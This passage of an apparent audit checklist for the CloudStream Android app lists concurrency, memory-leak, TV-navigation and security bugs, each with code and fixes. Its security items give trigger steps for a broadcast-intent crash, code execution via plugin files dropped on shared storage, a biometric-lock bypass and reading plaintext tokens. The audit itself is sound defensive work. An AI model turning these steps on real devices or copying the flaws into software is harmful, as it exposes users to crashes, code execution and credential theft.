      val hasValidExtension = allowedExtensions.any { name.endsWith(it, ignoreCase = true) }
      val isNotDisplayName = !name.equals(display, ignoreCase = true)
      val cleanName = cleanDisplayName(name)
      val matchesExactPrefix = cleanName.equals(cleanDisplay, ignoreCase = true) ||
              cleanName.matches(Regex("^" + Regex.escape(cleanDisplay) + "[._ -].*", RegexOption.IGNORE_CASE))
      return hasValidExtension && isNotDisplayName && matchesExactPrefix
  }
  ```
- **Verification Command / Method**:
  Run a test: `isMatchingSubtitle("Show S01E010.srt", "Show S01E01.mp4", "Show S01E01")` must return `false`.

---

#### - [ ] [ISSUE-COR-06] Broken Mutual Exclusion in APIHolder Reassigning AtomicList
- **Exact File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/MainAPI.kt:131-164`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `APIHolder`, `apis.withLock { apis = apis + plugin }` locks on the current instance of `apis`, then reassigns `apis` to a brand new instance. Concurrent threads calling `addPluginMapping` subsequently lock on the *new* instance, completely bypassing synchronization with threads holding the lock on the previous instance.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // MainAPI.kt:131-164
  var apis: AtomicList<MainAPI> = atomicListOf()
  var apiMap: Map<String, Int>? = null

  fun addPluginMapping(plugin: MainAPI) {
      apis.withLock {
          apis = apis + plugin // Reassigns the lock target!
      }
      initMap(true)
  }
  ```
- **Reproduction / Trigger**: Register plugins dynamically across multiple background coroutines simultaneously.
- **Impact Analysis**: Lost plugin registrations, race conditions in `apiMap` generation, and intermittent `IndexOutOfBoundsException` during provider lookups.
- **Recommended Fix**:
  Lock on a dedicated, final lock object:
  ```kotlin
  private val apisLock = SynchronizedObject()
  fun addPluginMapping(plugin: MainAPI) {
      synchronized(apisLock) {
          apis = apis + plugin
          initMap(true)
      }
  }
  ```
- **Verification Command / Method**:
  Inspect `MainAPI.kt:131-164` to verify the lock target is not reassigned inside the critical section.

---

#### - [ ] [ISSUE-COR-07] Exported PiP BroadcastReceiver Leaked on Activity Destruction + Remote Denial of Service Crash
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/player/PlayerView.kt:174, 504-530`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `PlayerView.kt`, `pipReceiver` is registered as `RECEIVER_EXPORTED` when entering Picture-in-Picture mode, but is only unregistered when transitioning back to fullscreen. If the user dismisses the PiP window via the system 'X', the activity is destroyed without unregistering the receiver, leaking the `Activity` context. Furthermore, `onReceive` indexes `CSPlayerEvent.entries[intent.getIntExtra(EXTRA_CONTROL_TYPE, 0)]` directly without bounds checking, allowing any third-party app to crash CloudStream.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // PlayerView.kt:504-530
  if (isInPictureInPictureMode) {
      pipReceiver = object : BroadcastReceiver() {
          override fun onReceive(context: Context, intent: Intent) {
              if (ACTION_MEDIA_CONTROL != intent.action) return
              player.handleEvent(
                  CSPlayerEvent.entries[intent.getIntExtra(EXTRA_CONTROL_TYPE, 0)], // CRASHES IF OUT OF BOUNDS!
                  source = PlayerEventSource.UI
              )
          }
      }
      val filter = IntentFilter().apply { addAction(ACTION_MEDIA_CONTROL) }
      activity?.registerReceiver(pipReceiver, filter, Context.RECEIVER_EXPORTED)
  } else {
      pipReceiver?.let { safe { activity?.unregisterReceiver(it) } }
  }
  ```
- **Reproduction / Trigger**: Dismiss PiP window by tapping 'X', or send `adb shell am broadcast -a ... --ei control_type 9999`.
- **Impact Analysis**: Activity memory leak (`ReceiverDispatcher` retention) and remote Denial-of-Service (DoS) crash triggered by any installed app.
- **Recommended Fix**:
  Unregister `pipReceiver` in `onDetachedFromWindow()` or `PlayerView.release()`. Safely validate event indices:
  ```kotlin
  val controlType = intent.getIntExtra(EXTRA_CONTROL_TYPE, -1)
  val event = CSPlayerEvent.entries.getOrNull(controlType) ?: return
  player.handleEvent(event, source = PlayerEventSource.UI)
  ```
- **Verification Command / Method**:
  Verify bounds check with `getOrNull` in `PlayerView.kt:510` and lifecycle unregistration in `onDetachedFromWindow`.

---

#### - [ ] [ISSUE-COR-08] Static ActivityResultLauncher in CommonActivity Overwritten and Leaked
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/CommonActivity.kt:260-273`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: `CommonActivity.init()` registers an activity result contract and stores the resulting `ActivityResultLauncher` in a static property: `MainActivity.activityResultLauncher = componentActivity.registerForActivityResult(...)`. If another activity calls `init()`, the previous launcher is overwritten, and the static variable holds a strong reference to the destroyed `Activity`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CommonActivity.kt:260-273
  MainActivity.activityResultLauncher =
      componentActivity.registerForActivityResult(ActivityResultContracts.StartActivityForResult()) { result ->
          ...
      }
  ```
- **Reproduction / Trigger**: Open activities that invoke `CommonActivity.init()` and rotate the screen or navigate between activities.
- **Impact Analysis**: Memory leak of Activity instances and dropped activity results.
- **Recommended Fix**:
  Scope the result launcher to the specific activity instance, or clear `MainActivity.activityResultLauncher = null` in `onDestroy()`.
- **Verification Command / Method**:
  Inspect `CommonActivity.kt:260` to ensure static retention of Activity references is eliminated.

---

#### - [ ] [ISSUE-COR-09] VideoDownloadService Started via Notification Never Calls stopSelf()
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/services/VideoDownloadService.kt:20-44`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: `VideoDownloadService` is an Android `Service` invoked by notification action buttons (resume, pause, delete). In `onStartCommand()`, it dispatches coroutines using `downloadScope.launch { ... }` and returns `START_NOT_STICKY`. However, it never calls `stopSelf(startId)`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // VideoDownloadService.kt:20-44
  override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
      if (intent != null) {
          ...
          downloadScope.launch { ... }
      }
      return START_NOT_STICKY // Never calls stopSelf()!
  }
  ```
- **Reproduction / Trigger**: Click "Resume" or "Pause" on any download notification.
- **Impact Analysis**: The service remains running in the background indefinitely, consuming OS process memory and increasing battery drain.
- **Recommended Fix**:
  Invoke `stopSelf(startId)` once the dispatched coroutine finishes:
  ```kotlin
  downloadScope.launch {
      try {
          // handle action
      } finally {
          stopSelf(startId)
      }
  }
  ```
- **Verification Command / Method**:
  Inspect `VideoDownloadService.kt` to ensure `stopSelf` is called on all paths.

---

#### - [ ] [ISSUE-COR-10] BackupWorkManager Marks doWork() Success Immediately While Backup Writes Asynchronously
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/services/BackupWorkManager.kt:93-95`
  - `app/src/main/java/com/lagradost/cloudstream3/utils/BackupUtils.kt:209`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `BackupWorkManager.doWork()`, the worker calls `BackupUtils.backup(context)` and immediately returns `Result.success()`. However, `BackupUtils.backup` is not a suspending function; it launches an un-awaited background coroutine via `ioSafe { ... }`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // BackupWorkManager.kt:93-95
  BackupUtils.backup(context)
  return Result.success()

  // BackupUtils.kt:209
  fun backup(context: Context?) = ioSafe { ... }
  ```
- **Reproduction / Trigger**: Trigger an automated scheduled backup via WorkManager.
- **Impact Analysis**: WorkManager considers the job finished instantly and releases its wakelock, allowing the Android OS to terminate the process mid-write, leading to truncated or corrupted backup files.
- **Recommended Fix**:
  Convert `BackupUtils.backup` to a `suspend fun` and await it in `BackupWorkManager`:
  ```kotlin
  // BackupWorkManager.kt
  val success = BackupUtils.backupSuspend(context)
  return if (success) Result.success() else Result.retry()
  ```
- **Verification Command / Method**:
  Inspect `BackupWorkManager.kt:93` to confirm the backup operation is awaited before returning `Result.success()`.

---

#### - [ ] [ISSUE-COR-11] SubscriptionWorkManager Unbounded Parallel Downloads & Memory Pressure
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/services/SubscriptionWorkManager.kt:134-215`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `SubscriptionWorkManager`, `subscriptions.amap { ... }` launches unbounded concurrent coroutines for all subscribed titles. Inside each coroutine, `context.getImageBitmapFromUrl` decodes full-resolution bitmap posters. Furthermore, `++progress` is an unsynchronized mutation of a shared primitive from multiple threads.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // SubscriptionWorkManager.kt:134-215
  subscriptions.amap { savedData ->
      val poster = ioWork {
          savedData.posterUrl?.let { url ->
              context.getImageBitmapFromUrl(url, savedData.posterHeaders)
          }
      }
      updateProgress(max, ++progress, false) // Data race on ++progress!
  }
  ```
- **Reproduction / Trigger**: Run subscription sync with 50+ bookmarked shows on a low-memory device.
- **Impact Analysis**: Java heap exhaustion (`OutOfMemoryError`), background process termination, and incorrect progress reporting.
- **Recommended Fix**:
  Limit parallel concurrency using a `Semaphore` or chunked processing, and use `AtomicInteger` for progress tracking:
  ```kotlin
  val progress = AtomicInteger(0)
  val semaphore = Semaphore(3)
  subscriptions.map { savedData ->
      semaphore.withPermit {
          // process subscription
          updateProgress(max, progress.incrementAndGet(), false)
      }
  }
  ```
- **Verification Command / Method**:
  Inspect `SubscriptionWorkManager.kt:134` to confirm concurrency throttling.

---

#### - [ ] [ISSUE-COR-12] Subtitle Parser Offset and Length Index Corruption
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/player/CustomSubtitleDecoderFactory.kt:287-346`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: `CustomSubtitleDecoderFactory` decodes incoming subtitle data bytes into a UTF-8 string without slicing by `offset` and `length`. It then converts the entire decoded string back to a byte array (`str.toByteArray()`) and passes `minOf(array.size, offset)` and `minOf(array.size, length)` to `realDecoder?.parse(...)`. Because the string conversion and slicing change array bounds, `offset` and `length` point to invalid byte positions.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CustomSubtitleDecoderFactory.kt:287-346
  val inputString = getStr(data).first
  ...
  val array = str.toByteArray()
  realDecoder?.parse(
      array,
      minOf(array.size, offset),
      minOf(array.size, length),
      outputOptions,
      customOutput
  )
  ```
- **Reproduction / Trigger**: Play media with embedded or external ASS/SSA subtitles where subtitle chunks are delivered with non-zero buffer offsets.
- **Impact Analysis**: Subtitle decoding crashes with `IndexOutOfBoundsException` or corrupted subtitle cue timing and text.
- **Recommended Fix**:
  Slice the buffer using `offset` and `length` before decoding the string, and pass `0` and `array.size` to `realDecoder`.
- **Verification Command / Method**:
  Verify buffer slicing logic in `CustomSubtitleDecoderFactory.kt:287-346`.

---

#### - [ ] [ISSUE-COR-13] safeApiCall Converts CancellationException to Resource.Failure
- **Exact File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/mvvm/ArchComponentExt.kt:203-207, 214-225`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `ArchComponentExt.kt`, `safeApiCall` catches `CancellationException` and converts it into `Resource.Failure` unless `throwable.cause` is null. In structured coroutines, cancelling a coroutine scope must propagate `CancellationException` to terminate jobs cleanly. Swallowing it prevents proper cancellation cascades in ViewModels.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // ArchComponentExt.kt:203-207
  is CancellationException -> {
      throwable.cause?.let {
          throwAbleToResource(it)
      } ?: safeFail(throwable)
  }
  ```
- **Reproduction / Trigger**: Navigate away from a ViewModel while an API request is running.
- **Impact Analysis**: Coroutines fail to cancel, emitting failure error toasts/states to UI observers of destroyed fragments.
- **Recommended Fix**:
  Always rethrow `CancellationException`:
  ```kotlin
  if (throwable is CancellationException) throw throwable
  ```
- **Verification Command / Method**:
  Inspect `ArchComponentExt.kt:203-207` to confirm `CancellationException` is rethrown.

---

#### - [ ] [ISSUE-COR-14] DownloadedPlayerActivity moveTaskToBack Prevents Player Termination & Leaks Decoders
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/player/DownloadedPlayerActivity.kt:77, 63-76`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `DownloadedPlayerActivity.kt`, the back press callback executes `moveTaskToBack(true)` instead of finishing the activity. Because the activity is merely backgrounded rather than finished, ExoPlayer instances, hardware video decoders (`MediaCodec`), and audio tracks remain held in memory.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloadedPlayerActivity.kt:77
  attachBackPressedCallback("DownloadedPlayerActivity") { moveTaskToBack(true) }
  ```
- **Reproduction / Trigger**: Open downloaded playback and press the device back button.
- **Impact Analysis**: Hardware decoder exhaustion, preventing other media playback until the app process is killed.
- **Recommended Fix**:
  Finish the activity cleanly on back press:
  ```kotlin
  attachBackPressedCallback("DownloadedPlayerActivity") { finishAndRemoveTask() }
  ```
- **Verification Command / Method**:
  Verify back press behavior in `DownloadedPlayerActivity.kt:77`.

---

#### - [ ] [ISSUE-SEC-04] Insecure Dynamic Code Loading from Shared External Storage (`/sdcard`)
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/plugins/PluginManager.kt:186-189, 210-221, 611`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **High**
- **Description**: CloudStream defines `LOCAL_PLUGINS_PATH` on shared external storage (`/sdcard/Cloudstream3/plugins/`). When scanning for local plugins, it enumerates files in this directory and directly loads them using `PathClassLoader`. Any app with storage access can drop arbitrary dex/apk code into this directory.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // PluginManager.kt:186-189
  private val CLOUD_STREAM_FOLDER =
      Environment.getExternalStorageDirectory().absolutePath + "/Cloudstream3/"
  private val LOCAL_PLUGINS_PATH = CLOUD_STREAM_FOLDER + "plugins"

  // PluginManager.kt:611
  val loader = PathClassLoader(filePath, context.classLoader)
  ```
- **Reproduction / Trigger**: Place a malicious `.cs3` or `.zip` file into `/sdcard/Cloudstream3/plugins/`.
- **Impact Analysis**: Local Privilege Escalation and Arbitrary Code Execution. Untrusted bytecode is loaded into CloudStream's process, inheriting all permissions including `MANAGE_EXTERNAL_STORAGE` and `REQUEST_INSTALL_PACKAGES`.
- **Recommended Fix**:
  Restrict dynamic code loading strictly to internal app-private storage (`context.codeCacheDir` or `context.filesDir`). Set permissions to read-only before loading, and reject executable files originating from `Environment.getExternalStorageDirectory()`.
- **Verification Command / Method**:
  Inspect `PluginManager.kt:186-189` and verify plugins are only loaded from app-internal storage.

---

#### - [ ] [ISSUE-SEC-05] Default Third-Party Plugin Repository Fetched and Executed Without Signature Verification
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/plugins/RepositoryManager.kt:109-119`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **High**
- **Description**: `RepositoryManager.kt` hardcodes a default third-party repository (`phisher98/cloudstream-extensions-phisher`) hosted on GitHub. On fresh installations, plugins from this personal repository are automatically fetched, installed, and executed without cryptographic signature or checksum verification.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // RepositoryManager.kt:109-119
  const val DEFAULT_REPOSITORY_CODE = "864"
  val DEFAULT_REPOSITORY = RepositoryData(
      iconUrl = "https://raw.githubusercontent.com/phisher98/TVVVV/refs/heads/main/Icons/RepoIcon.png",
      name = "Phisher Repo",
      url = "https://raw.githubusercontent.com/phisher98/cloudstream-extensions-phisher/refs/heads/builds/repo.json",
      description = "Phisher Repository"
  )

  fun getPrebuiltRepositories(): Array<RepositoryData> {
      return getKey<Array<RepositoryData>>("PREBUILT_REPOSITORIES") ?: arrayOf(DEFAULT_REPOSITORY)
  }
  ```
- **Reproduction / Trigger**: Install CloudStream freshly and launch the app.
- **Impact Analysis**: Supply-chain compromise risk. If the third-party GitHub account or repository branch is compromised, malicious APKs will be delivered and executed across all CloudStream installations.
- **Recommended Fix**:
  Align with upstream CloudStream core policy: return `emptyArray()` by default (`getPrebuiltRepositories() { return emptyArray() }`). Require explicit user input to add repositories, or mandate digital signature verification against a trusted public key.
- **Verification Command / Method**:
  Inspect `RepositoryManager.kt:183` to ensure no unverified third-party repositories are bundled by default.

---

#### - [ ] [ISSUE-SEC-06] Biometric Authentication Lock Completely Bypassed on Single-Account Installations
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/account/AccountSelectActivity2.kt:99-125, 131-146`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **High**
- **Description**: In `AccountSelectActivity2.onCreate`, lines 99-125 check whether only one account exists (`initialState.accounts.data.size == 1`). If true, it calls `navigateToMainActivity()` and immediately returns. The biometric lock check at line 131 is positioned *after* this return, meaning biometric authentication is completely bypassed on all single-account installations.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // AccountSelectActivity2.kt:99-125
  if (
      !isFromMainActivity &&
      !isEditingFromMainActivity &&
      (skipAccountSelection || initialState.accounts.data.size == 1) // Evaluates TRUE
  ) {
      val currentAccount = initialState.accounts.data[initialState.lastLoginKeyIndex]
      if (currentAccount != null && currentAccount.lockPin == null) {
          DataStoreHelper.setAccount(currentAccount, ...)
          navigateToMainActivity() // Bypasses authentication!
          return
      }
  }

  // AccountSelectActivity2.kt:131-146 (NEVER REACHED)
  if (
      !isFromMainActivity &&
      !isEditingFromMainActivity &&
      isLayout(PHONE) &&
      settings.security.biometrics.get() &&
      deviceHasPasswordPinLock(this)
  ) {
      startBiometricAuthentication(...)
  }
  ```
- **Reproduction / Trigger**: On a device with a single account, enable "Biometric Lock" in Settings. Force close and relaunch the app.
- **Impact Analysis**: Complete authentication bypass. The app opens immediately without requesting fingerprint or face unlock.
- **Recommended Fix**:
  Move the biometric authentication check to the beginning of `onCreate`, before account bypass logic:
  ```kotlin
  if (settings.security.biometrics.get() && deviceHasPasswordPinLock(this)) {
      startBiometricAuthentication {
          proceedToAccountOrMain()
      }
      return
  }
  ```
- **Verification Command / Method**:
  Review `AccountSelectActivity2.kt:99-146` to ensure the biometric check precedes `navigateToMainActivity()`.

---

#### - [ ] [ISSUE-SEC-07] Plaintext Credential, Password, and OAuth Token Storage in Unencrypted SharedPreferences
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/utils/DataStore.kt:102-108, 172-180`
  - `app/src/main/java/com/lagradost/cloudstream3/syncproviders/AccountManager.kt:40-54`
  - `app/src/main/java/com/lagradost/cloudstream3/syncproviders/AuthAPI.kt:45-50, 88-91`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **High**
- **Description**: Authentication tokens (`accessToken`, `refreshToken`) and plaintext user credentials (passwords stored in `AuthToken.payload` for services like OpenSubtitles) are serialized into unencrypted JSON and saved to standard Android SharedPreferences (`rebuild_preference.xml`).
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DataStore.kt:102-108
  private fun getPreferences(context: Context): SharedPreferences {
      return context.getSharedPreferences(PREFERENCES_NAME, Context.MODE_PRIVATE)
  }

  // DataStore.kt:174-176
  getSharedPrefs().edit { putString(path, value?.toJsonLiteral()) }

  // AuthAPI.kt:45-49
  /** Sometimes AuthToken needs to be customized to store e.g. username/password */
  val payload: String? = null
  ```
- **Reproduction / Trigger**: Log into any provider account (e.g. OpenSubtitles or MAL), then inspect `/data/data/com.lagradost.cloudstream3/shared_prefs/rebuild_preference.xml`.
- **Impact Analysis**: Credential theft. Any rogue application with root access, ADB backup extraction, or device compromise can extract user passwords and persistent OAuth tokens.
- **Recommended Fix**:
  Use `EncryptedSharedPreferences` (Jetpack Security) backed by Android Keystore for sensitive credential storage:
  ```kotlin
  val masterKey = MasterKey.Builder(context)
      .setKeyScheme(MasterKey.KeyScheme.AES256_GCM)
      .build()
  val securePrefs = EncryptedSharedPreferences.create(
      context,
      "secure_prefs",
      masterKey,
      EncryptedSharedPreferences.PrefKeyEncryptionScheme.AES256_SIV,
      EncryptedSharedPreferences.PrefValueEncryptionScheme.AES256_GCM
  )
  ```
- **Verification Command / Method**:
  Verify sensitive token storage in `DataStore.kt` uses encryption.

---

#### - [x] [ISSUE-NAV-01] Android TV D-Pad Focus Black Hole at Home Root via Non-Existent View ID
- **File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/ui/home/HomeParentItemAdapter.kt:107`
  - `app/src/main/res/layout/fragment_home_head_tv.xml`
- **Domain / Category**: UI Components, TV Navigation & Leaks (TV Focus / Navigation)
- **Severity & Priority**: **High**
- **Description**: When running on Android TV (`isLayout(TV)`), the top row (position 0) of the Home RecyclerView sets its `nextFocusUp` ID to `R.id.tvtypes_chips`. However, in `fragment_home_head_tv.xml`, `tvtypes_chips` does not exist (the category chips on TV are nested inside `home_type_holder` and `home_bookmarked_holder`). When the TV user presses `DPAD_UP` from row 0, `CommonActivity.getNextFocus()` looks up `R.id.tvtypes_chips`, resolves to null, and focus search fails. Focus is trapped at the first content row, completely preventing the user from navigating up to the hero banner, continue watching row, or bookmarks.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // app/src/main/java/com/lagradost/cloudstream3/ui/home/HomeParentItemAdapter.kt:106-109
  val upId = if (isLayout(TV)) {
      if (position == 0) R.id.tvtypes_chips else null
  } else null
  ```
- **Reproduction / Trigger**: Launch CloudStream on Android TV or in TV layout mode. Navigate down to the first row of media posters. Press `DPAD_UP`. Focus fails to move upward and remains pinned on the first row.
- **Impact Analysis**: Major navigation failure on Android TV. Users cannot access Continue Watching, Resume Playback, or top navigation buttons via standard remote control D-Pad input.
- **Recommended Fix**:
  Update `upId` in `HomeParentItemAdapter.kt` to target `R.id.home_preview_info_btt` or dynamically resolve to the lowest visible view in `fragment_home_head_tv` (e.g. `home_watch_child_recyclerview` if populated, or `home_preview_info_btt`).
- **Verification Command / Method**:
  Verify `HomeParentItemAdapter.kt:107` does not reference the non-existent `R.id.tvtypes_chips`.

---

#### - [x] [ISSUE-NAV-02] Android TV Focus Trap in Home Header When Watch History and Bookmarks Are Empty
- **File Path & Line Number(s)**:
  - `app/src/main/res/layout/fragment_home_head_tv.xml:48`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/home/HomeFragment.kt:700-720`
- **Domain / Category**: UI Components, TV Navigation & Leaks (TV Focus / Navigation)
- **Severity & Priority**: **High**
- **Description**: In `fragment_home_head_tv.xml`, `home_preview_info_btt` hardcodes `android:nextFocusDown="@id/home_watch_child_recyclerview"`. When the user performs a new install or has cleared their watch history, `home_watch_holder` has `isVisible = false`. In `CommonActivity.continueGetNextFocus()`, if the target view is not visible, it attempts to fall back to `home_type_holder`, which is also gone when bookmarks are empty. The focus chain breaks, preventing the user from navigating from the preview banner down into the content rows.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```xml
  <!-- app/src/main/res/layout/fragment_home_head_tv.xml:47-51 -->
  <com.google.android.material.button.MaterialButton
      android:id="@+id/home_preview_info_btt"
      ...
      android:nextFocusDown="@id/home_watch_child_recyclerview" />
  ```
- **Reproduction / Trigger**: Clear watch history and launch CloudStream in TV mode. Focus the hero preview banner button and press `DPAD_DOWN`. Focus gets trapped on the preview button and cannot descend to content rows.
- **Impact Analysis**: Home screen browsing is deadlocked for new users or users with empty watch histories on Android TV devices.
- **Recommended Fix**:
  Dynamically set `nextFocusDownId` in `HomeFragment.kt` based on whether `home_watch_holder.isVisible` is true; if false, point directly to `home_master_recycler` or row 0.
- **Verification Command / Method**:
  Inspect `fragment_home_head_tv.xml` and `HomeFragment.kt` to ensure downward focus resolves to a visible element when watch history is empty.

---

#### - [x] [ISSUE-NAV-03] Android TV D-Pad Navigation Trap in Downloads Fragment When List is Empty
- **File Path & Line Number(s)**:
  - `app/src/main/res/layout/fragment_downloads.xml:303-325`
  - `app/src/main/java/com/lagradost/cloudstream3/CommonActivity.kt:472-475`
- **Domain / Category**: UI Components, TV Navigation & Leaks (TV Focus / Navigation)
- **Severity & Priority**: **High**
- **Description**: In `fragment_downloads.xml`, `download_list` is tagged with `@string/tv_no_focus_tag` and placed between the top buttons and `download_queue_button`. In `CommonActivity.kt:472-475`, focus navigation evaluates `parent.isNotEmpty()` on the target view group. When `download_list` is an empty `RecyclerView`, `parent.isNotEmpty()` evaluates to `false`, causing `hasChildrenThatWantsFocus` to evaluate to `false`. Because `download_list` is not focusable itself and has no focusable children, `CommonActivity.getNextFocus()` returns `null`. Navigating down from `download_stream_button_tv` or up from `download_queue_button` fails: once focus enters `download_queue_button`, pressing `DPAD_UP` returns `null` because `download_list` has 0 children, completely trapping focus at the bottom of the screen.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```xml
  <!-- fragment_downloads.xml:303-325 -->
  <androidx.recyclerview.widget.RecyclerView
      android:id="@+id/download_list"
      android:tag="@string/tv_no_focus_tag"
      android:nextFocusDown="@id/download_queue_button" />

  <LinearLayout
      android:id="@+id/download_queue_button"
      android:focusable="true"
      android:nextFocusUp="@id/download_list" />
  ```
  ```kotlin
  // CommonActivity.kt:472-475
  val hasChildrenThatWantsFocus = (next as? ViewGroup)?.let { parent ->
      parent.descendantFocusability == ViewGroup.FOCUS_AFTER_DESCENDANTS && parent.isNotEmpty()
  } ?: false
  if (!next.isFocusable && shown && !hasChildrenThatWantsFocus) return null
  ```
- **Reproduction / Trigger**: Open Downloads screen with zero downloaded files on Android TV. Navigate to the Queue button at the bottom. Attempt to press `DPAD_UP`. Focus remains stuck on the Queue button.
- **Impact Analysis**: Complete TV D-Pad lockup on the Downloads screen when no downloaded content is present.
- **Recommended Fix**:
  In `CommonActivity.kt:getNextFocus()`, handle empty ViewGroups or `tvNoFocusTag` by falling back to `focusSearch`:
  ```kotlin
  if (parent.tag == tvNoFocusTag) {
      if (parent is ViewGroup && parent.isNotEmpty()) {
          val focus = parent.focusSearch(direction)
          if (focus != null) return focus
      }
      return null
  }
  ```
  Additionally, when `cards.value.isEmpty()`, dynamically set `download_queue_button.nextFocusUpId = R.id.download_stream_button_tv` and `download_stream_button_tv.nextFocusDownId = R.id.download_queue_button`.
- **Verification Command / Method**:
  Verify D-Pad navigation between `download_stream_button_tv` and `download_queue_button` when `download_list` has zero items.

---

#### - [x] [ISSUE-MEM-02] SubtitlesFragment and ChromecastSubtitlesFragment Leaked Permanently in Static CommonActivity Event
- **File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/ui/subtitles/SubtitlesFragment.kt:425, 450`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/subtitles/ChromecastSubtitlesFragment.kt:165, 179`
- **Domain / Category**: UI Components, TV Navigation & Leaks (Memory Leak)
- **Severity & Priority**: **High**
- **Description**: `CommonActivity.onDialogDismissedEvent` is a static Companion property (`Event<(Int) -> Unit>`). In both `SubtitlesFragment` and `ChromecastSubtitlesFragment`, `onDialogDismissedEvent += ::onDialogDismissed` registers a bound method reference to the Fragment instance. Neither fragment unregisters this listener in `onDestroy()`. Every time the user opens subtitle settings, a new Fragment instance is permanently retained in static memory by `CommonActivity`, leaking Fragment views, bindings, and host contexts.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // SubtitlesFragment.kt:423-426, 449-450
  override fun onDestroy() {
      super.onDestroy()
      onColorSelectedEvent -= ::onColorSelected
      // MISSING: onDialogDismissedEvent -= ::onDialogDismissed
  }
  ...
  override fun onBindingCreated(binding: SubtitleSettingsBinding) {
      ...
      onColorSelectedEvent += ::onColorSelected
      onDialogDismissedEvent += ::onDialogDismissed
  ```
- **Reproduction / Trigger**: Open and dismiss Subtitle Settings 5 times during playback. Inspect memory heap: 5 separate instances of `SubtitlesFragment` remain reachable via `CommonActivity.Companion.onDialogDismissedEvent`.
- **Impact Analysis**: Linear accumulation of leaked Fragment instances and Activity references over a single viewing session.
- **Recommended Fix**:
  Add `onDialogDismissedEvent -= ::onDialogDismissed` to `onDestroy()` in both `SubtitlesFragment` and `ChromecastSubtitlesFragment`.
- **Verification Command / Method**:
  Inspect `SubtitlesFragment.kt` and `ChromecastSubtitlesFragment.kt` `onDestroy()` to verify `onDialogDismissedEvent` unregistration.

---

#### - [ ] [ISSUE-MEM-03] ViewModels Constructing and Showing Alert Dialogs Directly, Leaking Context and Causing BadTokenException
- **File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/ui/result/ResultViewModel2.kt:1037-1141`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/download/DownloadViewModel.kt:553-585`
- **Domain / Category**: UI Components, TV Navigation & Leaks (Memory Leak / Architecture)
- **Severity & Priority**: **High**
- **Description**: Passing an Activity `Context` into ViewModel methods (`checkAndWarnDuplicates`, `showDeleteConfirmationDialog`) violates the Android MVVM lifecycle contract. If the user rotates the device or navigates away while the dialog is visible or during an asynchronous check, the ViewModel holds the destroyed Activity context, and any subsequent window operation causes `android.view.WindowManager$BadTokenException: Unable to add window -- token android.os.BinderProxy is not valid; is your activity running?`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // ResultViewModel2.kt:1037-1141
  fun checkAndWarnDuplicates(context: Context, ...) {
      val builder = AlertDialog.Builder(context)
      ...
      builder.show().setDefaultFocus()
  }

  // DownloadViewModel.kt:553-585
  private fun showDeleteConfirmationDialog(
      context: Context,
      message: String,
      ids: Set<Int>,
      parentIds: Set<Int>
  ) {
      val builder = AlertDialog.Builder(context)
      builder.setTitle(title)
          ...
          .show().setDefaultFocus()
  }
  ```
